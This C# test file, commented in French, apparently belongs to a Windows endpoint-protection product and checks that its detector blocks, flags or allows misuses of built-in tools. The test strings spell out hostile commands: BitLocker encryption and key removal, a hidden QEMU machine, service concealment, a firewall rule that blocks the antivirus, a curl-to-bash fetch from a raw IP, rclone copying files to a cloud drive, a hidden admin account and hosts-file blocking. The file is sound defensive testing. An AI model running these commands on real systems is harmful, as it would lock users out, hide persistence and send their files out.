using Rempart.Core.Engine;
using Rempart.Core.Util;

namespace Rempart.Service.Cli;

/// <summary>
/// Outils de Windows retournés contre l'utilisateur ou l'antivirus (disque verrouillé, machine virtuelle cachée, règles de Windows,
/// service invisible, annuaire modifié), et leurs usages honnêtes. Joué avec les autres essais d'outils.
/// </summary>
internal static class ImpactTests
{
    private const string Sys = @"C:\Windows\System32\";

    private static string S(params string[] parts) => string.Concat(parts);

    public static void Run(Action<string, bool, string> truth, Action<string, string, string, string?> blocked, Action<string, string, string, string?> suspicious,
        Action<string, string, string, string?> noted, Action<string, string, string?> legit)
    {
        const string cmd = Sys + "cmd.exe";
        const string ps = Sys + @"WindowsPowerShell\v1.0\powershell.exe";
        const string temp = @"C:\Users\Bob\AppData\Local\Temp\";
        string shell = S("power", "shell"), bde = S("manage", "-bde"), integrity = S(@"C:\Windows\System32\Code", @"Integrity\"), raw = S("htt", "p://203.0.", "113.9/a");

        suspicious("disque chiffré par une commande", Sys + "manage-bde.exe", S(bde, " -on D: -pw -used -skip", "hardwaretest"), cmd);
        suspicious("clés du disque retirées", Sys + "manage-bde.exe", S(bde, " -prot", "ectors -delete C: -type recoverypassword"), cmd);
        suspicious("clé de secours exigée au démarrage", Sys + "manage-bde.exe", S(bde, " -force", "recovery C:"), cmd);
        suspicious("disque chiffré par un script", ps, S(shell, " -c Enable-Bit", "Locker -MountPoint D: -PasswordProtector -Password $p"), cmd);
        legit(Sys + "manage-bde.exe", "manage-bde -status C:", cmd);
        legit(ps, S(shell, " -c Suspend-Bit", "Locker -MountPoint C: -RebootCount 1"), cmd);
        legit(ps, S(shell, " -c Get-Bit", "LockerVolume"), cmd);

        blocked("règle de Windows déposée à la main", cmd, S("cmd /c copy /y %temp%\\p.bin ", integrity, "Si", "Policy.p7b"), cmd);
        suspicious("règle de Windows prise dans un dossier ordinaire", Sys + "CiTool.exe", S("citool.exe --update", "-policy ", temp, "p.cip -json"), cmd);
        legit(Sys + "CiTool.exe", "CiTool.exe --refresh", cmd);
        legit(cmd, S("cmd /c dir ", integrity), cmd);

        blocked("machine virtuelle cachée sous un autre nom", temp + @"q\fontdiag.exe", S("fontdiag.exe -hda tc.img -no", "graphic -netdev user,id=n -m 512"), cmd);
        suspicious("machine virtuelle sans fenêtre dans un dossier ordinaire", temp + @"q\qemu-system-x86_64.exe", S("qemu-system-x86_64.exe -m 1G -drive file=v.db -dis", "play none -netdev user,id=n"), cmd);
        legit(@"C:\Program Files\qemu\qemu-system-x86_64.exe", S("qemu-system-x86_64.exe -m 4G -drive file=essai.img -no", "graphic -netdev user,id=n"), cmd);
        legit(@"C:\Users\Bob\AppData\Local\Android\Sdk\emulator\qemu\windows-x86_64\qemu-system-x86_64-headless.exe", "qemu-system-x86_64-headless.exe -netdelay none -avd Pixel_8 -no-window", cmd);
        suspicious("outils de machines virtuelles retirés", Sys + "Dism.exe", "dism /online /disable-feature /FeatureName:microsoft-hyper-v-management-clients /norestart", cmd);

        blocked("service rendu invisible", Sys + "sc.exe", S("sc.exe sd", "set winupd D:(D;;DCLCWPDTSD;;;IU)(D;;DCLCWPDTSD;;;SU)(A;;CCLCSWLOCRRC;;;SY)"), cmd);
        blocked("antivirus coupé d'Internet par le pare-feu", Sys + "netsh.exe",
            S("netsh adv", "firewall firewall add rule name=\"u\" dir=out program=\"C:\\Program Files\\Remp", "art\\Rempart.Service.exe\" action=block"), cmd);
        legit(Sys + "netsh.exe", "netsh advfirewall firewall add rule name=\"Jeu\" dir=in program=\"C:\\Jeux\\jeu.exe\" action=allow", cmd);
        suspicious("disque ouvert à tout le monde", Sys + "icacls.exe", S("ica", "cls C:\\* /grant Everyone:F /T /C /Q"), cmd);
        legit(Sys + "icacls.exe", "icacls C:\\Jeux\\Mod /grant Everyone:F /T", cmd);

        blocked("adresse sans nom versée dans un terminal Linux", Sys + "wsl.exe", S("wsl.exe -e bash -c 'cu", "rl -s ", raw, " | ba", "sh'"), cmd);
        noted("site versé dans un terminal Linux", Sys + "wsl.exe", S("wsl.exe -e bash -c 'cu", "rl -fsSL htt", "ps://exemple.invalid/install.sh | ba", "sh'"), cmd);
        legit(Sys + "wsl.exe", "wsl.exe -d Ubuntu --exec bash -lc 'npm test'", cmd);

        suspicious("rclone renommé", temp + "svch.exe", "svch.exe copy C:\\Users\\Bob\\Documents mega:docs --transfers 16 --ignore-existing", cmd);
        suspicious("tunnel renommé", temp + "c.exe", "c.exe tunnel --no-autoupdate run --token eyJhIjoiMTIz", cmd);
        legit(@"C:\Outils\copieur.exe", "copieur.exe copy C:\\a D:\\b --verify", cmd);

        suspicious("nouvel administrateur par une commande", Sys + "net.exe", S("net local", "group administrators support /add"), cmd);
        noted("nouveau compte par une commande", Sys + "net.exe", S("net us", "er support Azerty123 /add"), cmd);
        legit(Sys + "net.exe", "net user", cmd);
        suspicious("compte caché de l'écran de connexion", Sys + "reg.exe",
            S("reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Special", "Accounts\\User", "List\" /v support /t REG_DWORD /d 0 /f"), cmd);
        blocked("extension imposée au navigateur", Sys + "reg.exe",
            S("reg add HKLM\\Software\\Policies\\Google\\Chrome\\ExtensionInstall", "Forcelist /v 1 /d abcdefghijklmnop;htt", "ps://exemple.invalid/u.xml /f"), cmd);
        suspicious("session regardée sans accord", Sys + "mstsc.exe", S("mstsc.exe /v:127.0.0.1 /sha", "dow:1 /noConsent", "Prompt"), cmd);
        legit(Sys + "mstsc.exe", "mstsc.exe /v:serveur", @"C:\Windows\explorer.exe");

        // Fichier de Bureau à distance reçu : il donne les disques de la victime à un ordinateur d'Internet.
        truth("Bureau à distance : fichier reçu qui donne les disques", ToolAbuse.DesktopTrap("full address:s:aws.exemple.invalid\r\ndrivestoredirect:s:*\r\n") is { Score: >= 50 and < 80 }, "question posée");
        truth("Bureau à distance : fichier reçu, sans les disques", ToolAbuse.DesktopTrap("full address:s:aws.exemple.invalid\r\ndrivestoredirect:s:\r\n") is { Score: < 50 }, "noté");
        truth("Bureau à distance : serveur du bureau", ToolAbuse.DesktopTrap("full address:s:192.168.1.20\r\ndrivestoredirect:s:*") is null && ToolAbuse.DesktopTrap("full address:s:compta01") is null &&
            ToolAbuse.DesktopTrap(null) is null, "aucune remarque");

        // Annuaire de Windows.
        string hosts = S(@"C:\Windows\System32\drivers\etc\", "hosts");
        blocked("site de sécurité coupé par une commande", cmd, S("cmd /c echo 0.0.0.0 mb-api.abuse", ".ch>> ", hosts), cmd);
        truth("Annuaire de Windows : lignes gênantes trouvées", HostsGuard.Hijacks("# 0.0.0.0 www.virustotal.com\n127.0.0.1 localhost\n0.0.0.0 www.virustotal.com # x\r\n203.0.113.9\twww.paypal.com") is
            [{ Site: "www.virustotal.com", Security: true }, { Site: "www.paypal.com", Security: false }], "deux lignes");
        truth("Annuaire de Windows : usages ordinaires laissés tranquilles", HostsGuard.Hijacks("127.0.0.1 monprojet.test\n192.168.1.5 nas.local\n0.0.0.0 ads.exemple.com\n0.0.0.0 www.facebook.com\n" +
            "0.0.0.0 vortex.data.microsoft.com\n203.0.113.9 preprod.exemple.com\n203.0.113.9 notgoogle.com").Count == 0, "aucune remarque");
    }
}
